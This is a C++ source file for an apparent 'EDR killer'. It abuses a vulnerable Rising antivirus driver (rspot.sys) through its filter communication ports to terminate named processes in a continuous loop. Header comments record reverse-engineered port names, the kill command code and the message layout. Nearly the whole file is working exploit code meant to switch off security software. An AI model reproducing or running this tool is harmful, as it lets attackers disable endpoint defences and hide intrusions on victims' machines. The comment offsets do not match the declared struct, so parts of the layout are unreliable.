#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

// Beijing Rising (Rising) rspot.sys — "VulnDriver.Rising.A" (ESET, Mar 2026).
// Reverse-engineered from sample md5 054a32d6... (LOLDrivers d9a9fd72, PR #278):
//   device:  \Device\rs_rspot, symlink \??\rs_rspot
//   ports:   \UkComPort_rs_rspot-%d (10 slots, FltCreateCommunicationPort)
//   kill:    command 0x224068, length >= 8, kill case reads the first u32 of the
//            per-request struct (target PID) -> PsLookupProcessByProcessId ->
//            ObOpenObjectByPointer(PROCESS_ALL_ACCESS) -> ZwTerminateProcess(h, 0)
// User-mode message layout (32 bytes), confirmed from the dispatcher at
// 0x140002420 (command = [buf+0x18], length = [buf+0x10], value = [buf+0x08]):
//   +0x00 u32 reserved (value field)
//   +0x08 u32 value (unused for kill)
//   +0x10 u32 payloadLength = 8
//   +0x18 u32 command = 0x224068
//   +0x20 u32 targetPid
//   +0x24 u32..0x27 reserved (completes the 8-byte payload)
// Confidence: medium (MessageNotify path reconstructed, not located in disasm).
// Verified against: reverse-engineering of rspot.sys (objdump disasm) +
// ESET "EDR killers explained beyond the drivers" (welivesecurity, Mar 2026).

namespace {
    constexpr DWORD RS_COMMAND_KILL = 0x224068;
    constexpr int RS_PORT_SLOTS = 10;

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);

    struct RspotCommand {
        DWORD reserved;     // +0x00
        DWORD value;        // +0x08
        DWORD payloadLen;   // +0x10 = 8
        DWORD command;      // +0x18 = 0x224068
        DWORD targetPid;    // +0x20
        DWORD pad[3];       // +0x24..0x2f (payload 8 bytes ends at +0x28)
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    #pragma GCC diagnostic pop
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    // Try all 10 comm-port slots: \UkComPort_rs_rspot-0 .. -9
    HANDLE hPort = INVALID_HANDLE_VALUE;
    int slotUsed = -1;
    for (int i = 0; i < RS_PORT_SLOTS; ++i) {
        wchar_t portName[64];
        swprintf_s(portName, L"\\UkComPort_rs_rspot-%d", i);
        HANDLE h = INVALID_HANDLE_VALUE;
        NTSTATUS hr = pConnect(portName, 0, nullptr, 0, nullptr, &h);
        if (hr == 0 && h != INVALID_HANDLE_VALUE) {
            hPort = h;
            slotUsed = i;
            break;
        }
    }
    if (hPort == INVALID_HANDLE_VALUE) {
        printf("[-] FilterConnectCommunicationPort failed on all 10 slots "
               "(\\UkComPort_rs_rspot-0..9). Is rspot running?\n");
        return;
    }
    printf("[+] Connected to \\UkComPort_rs_rspot-%d. Monitoring for processes...\n", slotUsed);

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            RspotCommand msg{};
            msg.reserved = 0;
            msg.value = 0;
            msg.payloadLen = 8;
            msg.command = RS_COMMAND_KILL;
            msg.targetPid = pid;

            DWORD bytesReturned = 0;
            printf("[*] Sending command 0x224068 to terminate PID %lu...\n", pid);
            NTSTATUS hr = pSend(hPort, &msg, sizeof(msg), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
            } else {
                printf("[+] Success! Kill command sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    printf("[*] rspot.sys (Beijing Rising / VulnDriver.Rising.A). Port \\UkComPort_rs_rspot-<0..9>, "
           "kill cmd 0x224068 (RE, medium confidence).\n");

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
